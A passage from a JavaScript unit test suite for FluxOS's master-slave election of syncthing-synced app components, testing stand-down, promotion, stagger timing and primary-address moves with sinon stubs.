        sinon.stub(volumeService, 'mountFault').returns(null);
      });

      it('stops every g: component of the app while FDM names no primary', async () => {
        await runPass();

        stoodDown();
        sinon.assert.notCalled(primaryRole.promote);
      });

      it('stops them while FDM names this node', async () => {
        serviceHelperStub.resolves(namesNode('192.168.1.5'));

        await runPass();

        stoodDown();
      });

      it('takes a holder further down the list when the first cannot start the app', async () => {
        startable = { [PEER]: {}, [OTHER]: startable[PEER] };
        whole = { [PEER]: [], [OTHER]: whole[PEER] };

        await runPass();

        stoodDown(OTHER);
      });

      it('takes a folder that holds nothing as held in full', async () => {
        whole[PEER] = [`flux${WEB}`];
        syncthingFolderStateMachine.folderHoldsNothing.withArgs(`flux${DB}`).resolves(true);

        await runPass();

        stoodDown();
      });

      [
        ['every component can run', () => { cannotRun = []; }],
        ['the component can run again once the holders have answered', () => {
          runnableHere.readCannotRunHere.onSecondCall().resolves(() => []);
        }],
        ['no holder can start every g: component', () => { startable[PEER] = { [`flux${DB}`]: true }; }],
        ['no holder says what it could start', () => { startable[PEER] = undefined; }],
        ['the holder that can start it lacks part of one component\'s data', () => { whole[PEER] = [`flux${DB}`]; }],
        ['one holder has the data and another the containers', () => { whole = { [PEER]: [], [OTHER]: whole[PEER] }; }],
        ['the holder that can take over is not connected', () => { connected = new Set(['O']); }],
        ['the holder that can take over is shutting down', () => { shuttingDownNodesStub.resolves([PEER]); }],
        ['its operator stopped a g: component here', () => { locks[DB] = LOCKED; }],
        ['a g: component is changing its role', () => { sinon.stub(primaryRole, 'inTransition').withArgs(DB).returns('promoting'); }],
        ['what can run here cannot be read', () => { runnableHere.readCannotRunHere.rejects(new Error('database unavailable')); }],
      ].forEach(([when, arrange]) => {
        it(`stops nothing when ${when}`, async () => {
          arrange();

          await runPass();

          sinon.assert.notCalled(setDesired);
          sinon.assert.neverCalledWith(publish, 'masterSlave:handedOver');
        });
      });

      it('asks nobody whether it could take the app over while every component can run', async () => {
        cannotRun = [];

        await runPass();

        sinon.assert.notCalled(syncthingFolderStateMachine.findSyncedPeer);
      });

      describe('over a volume that is not mounted', () => {
        beforeEach(() => {
          missing = [];
          cannotRun = [{ identifier: WEB, reason: 'loop_unavailable' }];
          volumeService.mountFault.withArgs(`flux${WEB}`).returns('loop_unavailable');
        });

        // The monitor's mount check does not come to a folder that receives, and one left unpaused reads to the other holders as a whole copy.
        it('pauses that folder, and no other, before it stops anything', async () => {
          await runPass();

          sinon.assert.calledOnceWithExactly(primaryRole.pauseForVolumeAway, `flux${WEB}`);
          expect(primaryRole.pauseForVolumeAway.calledBefore(setDesired)).to.equal(true);
          sinon.assert.notCalled(primaryRole.demoteForSafety);
          stoodDown();
        });

        it('stops nothing while syncthing does not confirm it', async () => {
          primaryRole.pauseForVolumeAway.resolves({ status: 'error', data: { message: 'connect ECONNREFUSED' } });

          await runPass();

          sinon.assert.notCalled(setDesired);
        });

        it('leaves that folder as it is while no other holder can take the app over', async () => {
          startable = { [PEER]: {}, [OTHER]: {} };

          await runPass();

          sinon.assert.notCalled(primaryRole.pauseForVolumeAway);
        });
      });

      // A paused folder answers nothing of the other holders, whatever its index held.
      describe('with a folder this node\'s syncthing has paused', () => {
        beforeEach(() => {
          missing = [];
          cannotRun = [{ identifier: WEB, reason: 'mount_host_refused' }];
          volumeService.mountFault.withArgs(`flux${WEB}`).returns('mount_host_refused');
          paused = [`flux${WEB}`];
          whole[PEER] = [`flux${DB}`];
          startable[PEER][`flux${WEB}`] = true;
        });

        it('takes the word of a holder whose whole copy holds data, and has the folder paused and set to receive', async () => {
          await runPass();

          stoodDown();
          sinon.assert.calledOnceWithExactly(primaryRole.pauseForVolumeAway, `flux${WEB}`);
          sinon.assert.neverCalledWith(syncthingFolderStateMachine.findSyncedPeer, `flux${WEB}`);
        });

        it('stops nothing for a holder whose copy holds none', async () => {
          startable[PEER][`flux${WEB}`] = false;

          await runPass();

          sinon.assert.notCalled(setDesired);
        });

        it('asks its own syncthing again once the folder is no longer paused', async () => {
          paused = [];

          await runPass();

          sinon.assert.notCalled(setDesired);
          sinon.assert.calledWith(syncthingFolderStateMachine.findSyncedPeer, `flux${WEB}`);
        });
      });

      describe('with a folder this node\'s syncthing does not have', () => {
        beforeEach(() => {
          missing = [];
          cannotRun = [{ identifier: WEB, reason: 'mount_host_refused' }];
          volumeService.mountFault.withArgs(`flux${WEB}`).returns('mount_host_refused');
          folders = [`flux${DB}`];
          whole[PEER] = [`flux${DB}`];
          startable[PEER][`flux${WEB}`] = true;
        });

        it('takes the word of a holder whose whole copy holds data, and has no folder to make receive', async () => {
          await runPass();

          stoodDown();
          sinon.assert.notCalled(primaryRole.pauseForVolumeAway);
        });

        it('stops nothing for a holder whose copy holds none', async () => {
          startable[PEER][`flux${WEB}`] = false;

          await runPass();

          sinon.assert.notCalled(setDesired);
        });

        it('stops nothing for a holder this node is not connected to', async () => {
          connected = new Set();

          await runPass();

          sinon.assert.notCalled(setDesired);
        });

        it('stops nothing while syncthing cannot say which folders it has', async () => {
          syncthingServiceStub.rejects(new Error('connect ECONNREFUSED'));

          await runPass();

          sinon.assert.notCalled(setDesired);
        });
      });

      it('stops the g: components for one that does not sync', async () => {
        missing = [];
        cannotRun = [{ identifier: CACHE, reason: 'volume_damaged' }];

        await runPass();

        stoodDown();
      });

      // The syncthing monitor has stopped the one over the volume: the other still runs here.
      it('stops the g: component that is left when another was stopped over its volume', async () => {
        missing = [];
        committed = [DB];
        cannotRun = [{ identifier: WEB, reason: 'mount_host_refused' }];

        await runPass();

        expect(setDesired.args).to.deep.equal([[DB, 'stopped', REASON]]);
      });

      // After a FluxOS restart no decision is recorded for a container that runs.
      it('stops one that runs here with no decision recorded', async () => {
        missing = [];
        committed = [];
        appReconciler.hasControllerOpinion.returns(false);
        cannotRun = [{ identifier: CACHE, reason: 'loop_unavailable' }];

        await runPass();

        stoodDown();
      });

      describe('on a standby', () => {
        let count;

        beforeEach(() => {
          committed = [];
          missing = [];
          cannotRun = [{ identifier: CACHE, reason: 'loop_unavailable' }];
          dockerActualStub.callsFake(async () => ({ reachable: true, exists: true, running: false }));
          [DB, WEB].forEach((identifier) => globalState.receiveOnlySyncthingAppsCache.set(`flux${identifier}`, { restarted: true }));
          count = sinon.stub(fluxEventBus, 'count');
        });

        it('does not take the app over while another holder can', async () => {
          await runPass();

          sinon.assert.notCalled(primaryRole.promote);
          sinon.assert.notCalled(setDesired);
          sinon.assert.calledWith(count, 'masterSlave:decision', DB, 'leftToAnotherHolder');
        });

        it('takes it over while no holder can, with what it can run', async () => {
          startable = { [PEER]: {}, [OTHER]: {} };

          await runPass();

          expect(primaryRole.promote.args.map(([identifier]) => identifier)).to.deep.equal([DB, WEB]);
        });

        it('takes it over while what can run here cannot be read', async () => {
          runnableHere.readCannotRunHere.rejects(new Error('database unavailable'));

          await runPass();

          expect(primaryRole.promote.args.map(([identifier]) => identifier)).to.deep.equal([DB, WEB]);
        });

        it('takes it over once every component can run', async () => {
          cannotRun = [];

          await runPass();

          expect(primaryRole.promote.args.map(([identifier]) => identifier)).to.deep.equal([DB, WEB]);
        });
      });

      it('leaves it to the ordinary stand-down when FDM names another node', async () => {
        const standDown = sinon.stub(primaryRole, 'standDown').returns(true);
        serviceHelperStub.resolves(namesNode('192.168.1.90'));
        const names = Object.keys(startable[PEER]);
        const answer = { held: names, decided: names, startable: startable[PEER] };
        peerIdentityService.askSigned.callsFake(async () => ({ verdict: peerIdentityService.IdentityVerdict.VERIFIED, answer }));

        await runPass();

        sinon.assert.notCalled(setDesired);
        sinon.assert.calledTwice(standDown);
      });
    });

    it('counts a pass FDM names this node primary on while its folder is not ready yet', async () => {
      const appName = 'notreadyprimaryapp';
      sinon.stub(appsRuntimeState, 'operatorStopState').resolves(UNLOCKED);
      const count = sinon.stub(fluxEventBus, 'count');
      const runPass = electionFixture(
        appName,
        ['192.168.1.90:16127'],
        { receiveOnlyCache: new Map([[`flux${appName}`, { restarted: false }]]) },
      );
      syncthingServiceStub.resolves([{ path: `/root/.flux/ZelApps/flux${appName}`, type: 'receiveonly' }]);
      serviceHelperStub.resolves({ data: { status: 'success', data: { ips: ['192.168.1.5'] } } });

      await runPass();

      sinon.assert.calledWith(count, 'masterSlave:decision', appName, 'primaryObserved');
      sinon.assert.calledWith(count, 'masterSlave:decision', appName, 'notReady');
    });

    it('takes the per-place stagger from config, not from a literal', async () => {
      // Four call sites computed the wait from `index * 3 * 60 * 1000`, which is why
      // no harness suite exercises a staggered start: reaching one costs minutes of
      // wall clock, so the whole class went uncovered at rig level.
      //
      // Asserted to the millisecond against the CONFIGURED value, and the unit
      // config deliberately differs from the code's fallback - otherwise a
      // misspelled key would default to the same 3 minutes and read as wired.
      const appName = 'staggerconfigapp';
      const stagger = config.fluxapps.masterSlaveStaggerMs;
      expect(stagger, 'unit config must differ from the fallback or this proves nothing').to.not.equal(3 * 60 * 1000);
      sinon.stub(appsRuntimeState, 'operatorStopState').resolves(UNLOCKED);
      const logInfo = sinon.stub(log, 'info');
      const runPass = electionFixture(
        appName,
        ['192.168.1.90:16127'],
        { selfRunningSince: '2026-01-01T00:02:00.000Z' },
      );
      serviceHelperStub.resolves(fdmNoPrimary());
      axiosGetStub.resetBehavior();
      axiosGetStub.callsFake(peerAnswers({ held: [] }));
      const clock = sinon.useFakeTimers({ now: Date.now(), toFake: ['Date'] });

      // Index 1, no history: one place of wait.
      await runPass();
      expect(linesMatching(logInfo, 'scheduling app')).to.have.lengthOf(1);

      // One millisecond short: still not this node's turn.
      clock.tick(stagger - 1);
      logInfo.resetHistory();
      await runPass();
      expect(linesMatching(logInfo, 'starting docker component')).to.have.lengthOf(0);

      // And due on the millisecond the configured wait elapses.
      clock.tick(1);
      logInfo.resetHistory();
      await runPass();
      expect(linesMatching(logInfo, 'starting docker component')).to.have.lengthOf(1);
    });

    it('keeps the seed claim when a peer cannot be ruled out, rather than spending it on a non-answer', async () => {
      // The claim is what the seed decision is made FROM, and no decision was
      // reached. Spending it here drops this node to the index stagger on no
      // evidence - the exact wait the claim exists to remove, given up because a
      // peer did not answer.
      const appName = 'seedheldapp';
      sinon.stub(appsRuntimeState, 'operatorStopState').resolves(UNLOCKED);
      const logInfo = sinon.stub(log, 'info');
      const appId = `flux${appName}`;
      const cache = new Map([[appId, { restarted: true, designatedLeader: true }]]);
      const runPass = electionFixture(
        appName,
        ['192.168.1.90:16127', '192.168.1.91:16127'],
        { selfRunningSince: '2026-01-01T00:02:30.000Z', receiveOnlyCache: cache },
      );
      serviceHelperStub.resolves(fdmNoPrimary());
      // both peers silent, and this node has no view of either

      await runPass();

      expect(linesMatching(logInfo, 'holding the seed')).to.have.lengthOf(1);
      expect(linesMatching(logInfo, 'starting docker component')).to.have.lengthOf(0);
      expect(cache.get(appId).designatedLeader).to.equal(true);
    });

    it('keeps the component when the previous primary is silent and its sync connection is still alive', async () => {
      // FDM dropping a primary is not evidence that it stopped - its registration
      // lags reality in both directions. The remembered primary is the instance most
      // likely to still hold the volume, so a silence there keeps the component
      // rather than releasing it to an election.
      const appName = 'prevprimaryapp';
      sinon.stub(appsRuntimeState, 'operatorStopState').resolves(UNLOCKED);
      const logInfo = sinon.stub(log, 'info');
      const runPass = electionFixture(appName, ['192.168.1.90:16127']);

      // Cycle 1: FDM names the PEER, so this node records it as the previous primary.
      serviceHelperStub.resetBehavior();
      serviceHelperStub.resolves({ data: { status: 'success', data: { ips: ['192.168.1.90'] } } });
      axiosGetStub.resetBehavior();
      axiosGetStub.callsFake(peerAnswers({ held: [] }));
      await runPass();
      logInfo.resetHistory();

      // Cycle 2: FDM reports no primary and the peer has gone silent - but its
      // syncthing connection to this node is still open, so it is restarting.
      serviceHelperStub.resetBehavior();
      serviceHelperStub.resolves(fdmNoPrimary());
      axiosGetStub.resetBehavior();
      axiosGetStub.rejects(new Error('previous primary unreachable'));
      peerSyncthingSays('192.168.1.90:16127', 'valid');

      await runPass();

      expect(linesMatching(logInfo, 'still holds a live connection to it')).to.have.lengthOf(1);
      expect(linesMatching(logInfo, 'starting docker component')).to.have.lengthOf(0);
    });

    it('at index 0, does not start over another holder once the previous primary lets go', async () => {
      // The previous primary answering "not me" clears that one node only. A
      // third holder that has already taken over, and that FDM has not
      // registered yet, still holds the volume.
      const appName = 'prevprimaryindexzero';
      sinon.stub(appsRuntimeState, 'operatorStopState').resolves(UNLOCKED);
      const logInfo = sinon.stub(log, 'info');
      const runPass = electionFixture(appName, ['192.168.1.90:16127', '192.168.1.91:16127']);

      // Cycle 1: FDM names .90, so this node records it as the previous primary.
      serviceHelperStub.resetBehavior();
      serviceHelperStub.resolves({ data: { status: 'success', data: { ips: ['192.168.1.90'] } } });
      axiosGetStub.resetBehavior();
      axiosGetStub.callsFake(peerAnswers({ held: [] }));
      await runPass();
      logInfo.resetHistory();

      // Cycle 2: FDM names nobody. .90 holds nothing, but .91 runs it.
      serviceHelperStub.resetBehavior();
      serviceHelperStub.resolves(fdmNoPrimary());
      axiosGetStub.resetBehavior();
      axiosGetStub.callsFake((url) => peerAnswers({ held: url.includes('192.168.1.91') ? [`flux${appName}`] : [] })(url));

      await runPass();

      expect(linesMatching(logInfo, `app:${appName} is held on peer node (index 2)`)).to.have.lengthOf(1);
      expect(linesMatching(logInfo, 'starting docker component')).to.have.lengthOf(0);
    });

    it('does not start from the previous-primary path while this node holds no location for the app', async () => {
      // Absent from the order, staggerMs(-1) is negative and the start would be
      // due at once, ahead of every listed holder.
      const appName = 'prevprimaryunlistedself';
      sinon.stub(appsRuntimeState, 'operatorStopState').resolves(UNLOCKED);
      const logInfo = sinon.stub(log, 'info');
      const runPass = electionFixture(appName, ['192.168.1.90:16127', '192.168.1.91:16127']);
      serviceHelperStub.resetBehavior();
      serviceHelperStub.resolves({ data: { status: 'success', data: { ips: ['192.168.1.90'] } } });
      axiosGetStub.resetBehavior();
      axiosGetStub.callsFake(peerAnswers({ held: [] }));
      await runPass();

      serviceHelperStub.resetBehavior();
      serviceHelperStub.resolves(fdmNoPrimary());
      registryManagerStub.resolves([
        { name: appName, ip: '192.168.1.90:16127', runningSince: '2026-01-01T00:01:00.000Z' },
        { name: appName, ip: '192.168.1.91:16127', runningSince: '2026-01-01T00:02:00.000Z' },
      ]);
      logInfo.resetHistory();
      await runPass();

      expect(linesMatching(logInfo, 'this node holds no location for it yet')).to.have.lengthOf(1);
      expect(linesMatching(logInfo, 'starting docker component')).to.have.lengthOf(0);
    });

    describe('the primary\'s address', () => {
      const fdmNames = (ip) => ({ data: { status: 'success', data: { ips: [ip] } } });

      it('remembers a primary on a non-default port by that port, and judges its silence by its device there', async () => {
        const appName = 'upnpprimary';
        const PRIMARY = '192.168.1.90:16137';
        sinon.stub(appsRuntimeState, 'operatorStopState').resolves(UNLOCKED);
        const logInfo = sinon.stub(log, 'info');
        const runPass = electionFixture(appName, [PRIMARY]);
        serviceHelperStub.resetBehavior();
        serviceHelperStub.resolves(fdmNames('192.168.1.90'));
        axiosGetStub.resetBehavior();
        axiosGetStub.callsFake(peerAnswers({ held: [`flux${appName}`] }));
        await runPass();

        // Its location lapses and FDM names nobody; its address is silent, and this
        // node's syncthing is connected to its device.
        serviceHelperStub.resetBehavior();
        serviceHelperStub.resolves(fdmNoPrimary());
        registryManagerStub.resolves([{ name: appName, ip: '192.168.1.5:16127', runningSince: '2026-01-01T00:00:00.000Z' }]);
        axiosGetStub.resetBehavior();
        axiosGetStub.rejects(new Error('silent'));
        peerSyncthingSays(PRIMARY, 'valid');
        logInfo.resetHistory();
        await runPass();

        expect(axiosGetStub.getCalls().some((call) => String(call.args[0]).includes(PRIMARY))).to.equal(true);
        expect(linesMatching(logInfo, 'still holds a live connection to it')).to.have.lengthOf(1);
        expect(linesMatching(logInfo, 'starting docker component')).to.have.lengthOf(0);
      });

      it('reads FDM naming the address this node moved from as naming this node, and starts as its primary', async () => {
        const appName = 'movedself';
        sinon.stub(appsRuntimeState, 'operatorStopState').resolves(UNLOCKED);
        const logInfo = sinon.stub(log, 'info');
        const runPass = electionFixture(appName, ['192.168.1.90:16127']);
        primaryAddressStub.callsFake(async (name, ip) => (ip === '10.0.0.77' ? '192.168.1.5:16127' : ip));
        serviceHelperStub.resetBehavior();
        serviceHelperStub.resolves(fdmNames('10.0.0.77'));
        axiosGetStub.resetBehavior();
        axiosGetStub.callsFake(peerAnswers({ held: [] }));

        await runPass();

        expect(linesMatching(logInfo, 'starting docker component')).to.have.lengthOf(1);
      });

      it('knows itself at the address it moved to when FDM names the one it left', async () => {
        const appName = 'movedselfwindow';
        const MOVED_TO = '192.168.1.6:16127';
        sinon.stub(appsRuntimeState, 'operatorStopState').resolves(UNLOCKED);
        const logInfo = sinon.stub(log, 'info');
        const runPass = electionFixture(appName, ['192.168.1.90:16127']);
        // The move carried this node's rows to 192.168.1.6 and switched its
        // address there; FDM's old IP resolves there.
        fluxNetworkHelperStub.resolves(MOVED_TO);
        registryManagerStub.resolves([
          { name: appName, ip: MOVED_TO, runningSince: '2026-01-01T00:00:00.000Z' },
          { name: appName, ip: '192.168.1.90:16127', runningSince: '2026-01-01T00:01:00.000Z' },
        ]);
        primaryAddressStub.callsFake(async (name, ip) => (ip === '192.168.1.5' ? MOVED_TO : ip));
        serviceHelperStub.resetBehavior();
        serviceHelperStub.resolves(fdmNames('192.168.1.5'));
        axiosGetStub.resetBehavior();
        axiosGetStub.callsFake(peerAnswers({ held: [] }));

        await runPass();

        expect(linesMatching(logInfo, 'starting docker component')).to.have.lengthOf(1);
      });

      it('compares FDM\'s primary with the address it holds as the rows are read, not one it read before', async () => {
        const appName = 'movedselfmidpass';
        const MOVED_TO = '192.168.1.6:16127';
        sinon.stub(appsRuntimeState, 'operatorStopState').resolves(UNLOCKED);
        const logInfo = sinon.stub(log, 'info');
        const runPass = electionFixture(appName, ['192.168.1.90:16127']);
        registryManagerStub.resolves([
          { name: appName, ip: MOVED_TO, runningSince: '2026-01-01T00:00:00.000Z' },
          { name: appName, ip: '192.168.1.90:16127', runningSince: '2026-01-01T00:01:00.000Z' },
        ]);
        // The pass read 192.168.1.5 before asking FDM; the switch to 192.168.1.6
        // happened before the rows were read.
        ownAddressStub.callsFake(async (read) => read(MOVED_TO));
        primaryAddressStub.callsFake(async (name, ip) => (ip === '192.168.1.5' ? MOVED_TO : ip));
        serviceHelperStub.resetBehavior();
        serviceHelperStub.resolves(fdmNames('192.168.1.5'));
        axiosGetStub.resetBehavior();
        axiosGetStub.callsFake(peerAnswers({ held: [] }));

        await runPass();

        expect(primaryAddressStub.callCount, 'fixture: the pass resolved the primary FDM named').to.be.at.least(1);
        expect(linesMatching(logInfo, 'starting docker component')).to.have.lengthOf(1);
      });

      // A move applied to the location table, and every listener done with it.
      const applyMove = async (from, to) => {
        addressMoveEvents.emit(ADDRESS_MOVE_EVENTS.APPLIED, { from, to, broadcastedAt: Date.now() });
        await new Promise((resolve) => { setImmediate(resolve); });
        await new Promise((resolve) => { setImmediate(resolve); });
      };

      it('follows a remembered primary to the address it moved to, and takes over once it answers there that it stood down', async () => {
        const appName = 'movedpeer';
        const OLD = '192.168.1.90:16127';
        const MOVED = '192.168.1.91:16127';
        sinon.stub(appsRuntimeState, 'operatorStopState').resolves(UNLOCKED);
        const logInfo = sinon.stub(log, 'info');
        const runPass = electionFixture(appName, [OLD]);
        serviceHelperStub.resetBehavior();
        serviceHelperStub.resolves(fdmNames('192.168.1.90'));
        axiosGetStub.resetBehavior();
        axiosGetStub.callsFake(peerAnswers({ held: [`flux${appName}`] }));
        await runPass();

        // The primary moved and stood down. Its old address answers nobody.
        serviceHelperStub.resetBehavior();
        serviceHelperStub.resolves(fdmNoPrimary());
        registryManagerStub.resolves([
          { name: appName, ip: '192.168.1.5:16127', runningSince: '2026-01-01T00:00:00.000Z' },
          { name: appName, ip: MOVED, runningSince: '2026-01-01T00:01:00.000Z' },
        ]);
        logInfo.resetHistory();
        await applyMove(OLD, MOVED);
        axiosGetStub.resetBehavior();
        axiosGetStub.callsFake((url) => (url.includes(MOVED) ? peerAnswers({ held: [] })(url) : Promise.reject(new Error('old address unreachable'))));
        await runPass();

        expect(linesMatching(logInfo, `moved from ${OLD} to ${MOVED} - following it`)).to.have.lengthOf(1);
        expect(linesMatching(logInfo, 'starting docker component')).to.have.lengthOf(1);
      });

      it('follows a remembered primary whose port alone moved, and asks it at its new port', async () => {
        const appName = 'movedport';
        const OLD = '192.168.1.90:16127';
        const MOVED = '192.168.1.90:16157';
        sinon.stub(appsRuntimeState, 'operatorStopState').resolves(UNLOCKED);
        const logInfo = sinon.stub(log, 'info');
        const runPass = electionFixture(appName, [OLD]);
        serviceHelperStub.resetBehavior();
        serviceHelperStub.resolves(fdmNames('192.168.1.90'));
        axiosGetStub.resetBehavior();
        axiosGetStub.callsFake(peerAnswers({ held: [`flux${appName}`] }));
        await runPass();

        serviceHelperStub.resetBehavior();
        serviceHelperStub.resolves(fdmNoPrimary());
        registryManagerStub.resolves([
          { name: appName, ip: '192.168.1.5:16127', runningSince: '2026-01-01T00:00:00.000Z' },
          { name: appName, ip: MOVED, runningSince: '2026-01-01T00:01:00.000Z' },
        ]);
        logInfo.resetHistory();
        await applyMove(OLD, MOVED);
        axiosGetStub.resetBehavior();
        axiosGetStub.callsFake((url) => (url.includes(MOVED) ? peerAnswers({ held: [] })(url) : Promise.reject(new Error('old port closed'))));
        await runPass();

        expect(linesMatching(logInfo, `moved from ${OLD} to ${MOVED} - following it`)).to.have.lengthOf(1);
        expect(axiosGetStub.getCalls().some((call) => String(call.args[0]).includes(MOVED))).to.equal(true);
        expect(linesMatching(logInfo, 'starting docker component')).to.have.lengthOf(1);
      });

      it('reads no recorded moves in a pass, whether FDM names a primary or none', async () => {
        const appName = 'nomovesread';
        const PRIMARY = '192.168.1.90:16127';
        sinon.stub(appsRuntimeState, 'operatorStopState').resolves(UNLOCKED);
        sinon.stub(log, 'info');
        const moveReads = ['addressMovesFrom', 'addressMovesTo', 'currentAddressesOf', 'listedNodeMovedTo', 'appLocationFromEvents']
          .map((name) => sinon.spy(registryManager, name));
        const runPass = electionFixture(appName, [PRIMARY]);
        serviceHelperStub.resetBehavior();
        serviceHelperStub.resolves(fdmNames('192.168.1.90'));
        axiosGetStub.resetBehavior();
        axiosGetStub.callsFake(peerAnswers({ held: [`flux${appName}`] }));
        await runPass();
        serviceHelperStub.resetBehavior();
        serviceHelperStub.resolves(fdmNoPrimary());
        await runPass();

        moveReads.forEach((read) => sinon.assert.notCalled(read));
        expect(primaryAddressStub.callCount, 'fixture: the pass resolved the primary FDM named').to.be.at.least(1);
      });

      it('keeps a remembered primary where a node reported the app after the move away from that address', async () => {
        const appName = 'movedawayreused';
        const OLD = '192.168.1.90:16127';
        const MOVED = '192.168.1.91:16127';
        sinon.stub(appsRuntimeState, 'operatorStopState').resolves(UNLOCKED);
        const logInfo = sinon.stub(log, 'info');
        const runPass = electionFixture(appName, [OLD]);
        serviceHelperStub.resetBehavior();
        serviceHelperStub.resolves(fdmNames('192.168.1.90'));
        axiosGetStub.resetBehavior();
        axiosGetStub.callsFake(peerAnswers({ held: [`flux${appName}`] }));
        await runPass();

        // The move left a row of the app at the old address: reported after it,
        // by whichever node holds that address now.
        registryManagerStub.resolves([
          { name: appName, ip: '192.168.1.5:16127', runningSince: '2026-01-01T00:00:00.000Z' },
          { name: appName, ip: OLD, runningSince: '2026-01-01T00:01:00.000Z' },
        ]);
        logInfo.resetHistory();
        await applyMove(OLD, MOVED);

        expect(linesMatching(logInfo, 'following it')).to.have.lengthOf(0);
        expect(advancedWorkflows.isElectedPrimaryHere(appName, MOVED), 'the remembered primary moved to the new address').to.equal(false);
      });
    });

    it('keeps electing later g: apps when an earlier one is still held by its previous master', async () => {
      // Two g: apps on one node. The first is settled - its previous master (the
      // peer) still holds it, so there is nothing to elect. That must not cost the
      // SECOND app its cycle. Abandoning the pass here is invisible in the logs,
      // which is the failure this whole area keeps producing.
      const first = 'starvedfirst';
      const second = 'starvedsecond';
      sinon.stub(appsRuntimeState, 'operatorStopState').resolves(UNLOCKED);
      const logInfo = sinon.stub(log, 'info');

      dockerServiceStub.callsFake((name) => `flux${name}`);
      const installedApps = sinon.stub().resolves({
        status: 'success',
        data: [
          { name: first, version: 3, containerData: 'g:/syncdata' },
          { name: second, version: 3, containerData: 'g:/syncdata' },
        ],
      });
      globalState.receiveOnlySyncthingAppsCache.set(`flux${first}`, { restarted: true });
      globalState.receiveOnlySyncthingAppsCache.set(`flux${second}`, { restarted: true });
      fluxNetworkHelperStub.resolves('192.168.1.5:16127');
      // This node is index 0 for both, so the second app is startable the moment
      // it is reached - which makes "was it reached?" unambiguous.
      registryManagerStub.callsFake(async (name) => [
        { name, ip: '192.168.1.5:16127', runningSince: '2026-01-01T00:00:00.000Z' },
        { name, ip: '192.168.1.90:16127', runningSince: '2026-01-01T00:01:00.000Z' },
      ]);
      syncthingServiceStub.resolves({
        status: 'success',
        data: [
          { path: `/root/.flux/ZelApps/flux${first}`, type: 'sendreceive' },
          { path: `/root/.flux/ZelApps/flux${second}`, type: 'sendreceive' },
        ],
      });

      const runPass = async () => {
        await advancedWorkflows.masterSlaveApps(
          globalState, installedApps, https,
        );
      };

      // Cycle 1: FDM names the PEER as primary for both, so this node records it
      // as the previous master for each.
      serviceHelperStub.resetBehavior();
      serviceHelperStub.resolves({ data: { status: 'success', data: { ips: ['192.168.1.90'] } } });
      await runPass();
      logInfo.resetHistory();

      // Cycle 2: FDM reports no primary for either. The peer answers, and holds the
      // FIRST component only - so app one is settled and app two is free.
      serviceHelperStub.resetBehavior();
      serviceHelperStub.resolves(fdmNoPrimary());
      axiosGetStub.resetBehavior();
      axiosGetStub.callsFake(peerAnswers({ held: [`flux${first}`] }));

      await runPass();

      expect(linesMatching(logInfo, `app:${first} is held on peer node (previous primary)`)).to.have.lengthOf(1);
      // the assertion that discriminates: the pass carried on to the second app
      expect(linesMatching(logInfo, `starting docker component:${second}`)).to.have.lengthOf(1);
    });

    it('should handle apps with g: containerData (master-slave mode)', async () => {
      const appName = 'masterslaveapp';
      dockerServiceStub.returns('zel_masterslaveapp');

      const installedApps = sinon.stub().resolves({
        status: 'success',
        data: [
          {
            name: appName,
            version: 3,
            containerData: 'g:/syncdata',
          },
        ],
      });

      globalState.receiveOnlySyncthingAppsCache.set('zel_masterslaveapp', { restarted: true });

      // Mock FDM responses (no IP)
      serviceHelperStub.resolves(fdmNoPrimary());

      // Mock node IP
      fluxNetworkHelperStub.resolves('192.168.1.5:16127');

      // Mock running app list - this node is at index 0
      registryManagerStub.resolves([
        {
          name: appName,
          ip: '192.168.1.5:16127',
          runningSince: null,
        },
        {
          name: appName,
          ip: '192.168.1.10:16127',
          runningSince: null,
        },
      ]);

      // Mock syncthing folder check
      syncthingServiceStub.resolves({
        status: 'success',
        data: [
          {
            path: '/root/.flux/ZelApps/zel_masterslaveapp',
            type: 'sendreceive',
          },
        ],
      });

      // This should attempt to start the app since this node is at index 0
      await advancedWorkflows.masterSlaveApps(
        globalState,
        installedApps,
        https,
      );

      // Verify FDM was queried
      expect(serviceHelperStub.called).to.be.true;
    });

    it('should schedule non-index-0 nodes when no FDM IP and no history', async () => {
      const appName = 'masterslaveapp';
      dockerServiceStub.returns('zel_masterslaveapp');

      const installedApps = sinon.stub().resolves({
        status: 'success',
        data: [
          {
            name: appName,
            version: 3,
            containerData: 'g:/syncdata',
          },
        ],
      });

      globalState.receiveOnlySyncthingAppsCache.set('zel_masterslaveapp', { restarted: true });

      // Mock FDM responses (no IP)
      serviceHelperStub.resolves(fdmNoPrimary());

      // Mock node IP - this node is at index 1 (second in list)
      fluxNetworkHelperStub.resolves('192.168.1.10:16127');

      // Mock running app list - sorted by IP
      registryManagerStub.resolves([
        {
          name: appName,
          ip: '192.168.1.5:16127',
          runningSince: null,
        },
        {
          name: appName,
          ip: '192.168.1.10:16127', // This node
          runningSince: null,
        },
      ]);

      // Mock syncthing folder check
      syncthingServiceStub.resolves({
        status: 'success',
        data: [
          {
            path: '/root/.flux/ZelApps/zel_masterslaveapp',
            type: 'sendreceive',
          },
        ],
      });

      await advancedWorkflows.masterSlaveApps(
        globalState,
        installedApps,
        https,
      );

      // Node at index 1 should schedule start for 3 minutes later, not start immediately
      // This is verified by the function logic - it should NOT call appDockerRestart immediately
      expect(serviceHelperStub.called).to.be.true;
      expect(fluxNetworkHelperStub.called).to.be.true;
    });

    it('stops only the g: component on a standby node, leaving non-g siblings running', async () => {
      const appName = 'n8napp';
      const dockerService = require('../../ZelBack/src/services/dockerService');
      dockerServiceStub.returns('fluxn8n_n8napp');
      const appDockerStopStub = sinon.stub(dockerService, 'appDockerStop').resolves();
      // post-inversion, a standby records desired-stopped through the reconciler seam
      const appReconciler = require('../../ZelBack/src/services/appMonitoring/appReconciler');
      // The stand-down stops the container through the reconciler and waits for it,
      // then scans the folder and makes it receive.
      // Both components run here until the reconciler stops the g: one.
      const up = dockerRunning(['n8n_n8napp', 'pgcluster_n8napp']);
      const setControllerDesiredStub = sinon.stub(appReconciler, 'setControllerDesiredAndWait')
        .callsFake(async (identifier) => { up.delete(identifier); return true; });
      sinon.stub(syncthingService, 'scanFolder').resolves();

      // Mixed compose app: n8n uses g: master/slave, pgcluster needs all instances running
      const installedApps = sinon.stub().resolves({
        status: 'success',
        data: [
          {
            name: appName,
            version: 8,
            compose: [
              { name: 'n8n', containerData: 'g:/home/node/.n8n' },
              { name: 'pgcluster', containerData: '/var/lib/postgresql/data' },
            ],
          },
        ],
      });
      // Both components currently running on this node

      // FDM reports the primary is another node
      serviceHelperStub.resolves({ data: { status: 'success', data: { ips: ['192.168.1.99'] } } });
      // This node's address differs from the FDM primary -> we are a standby
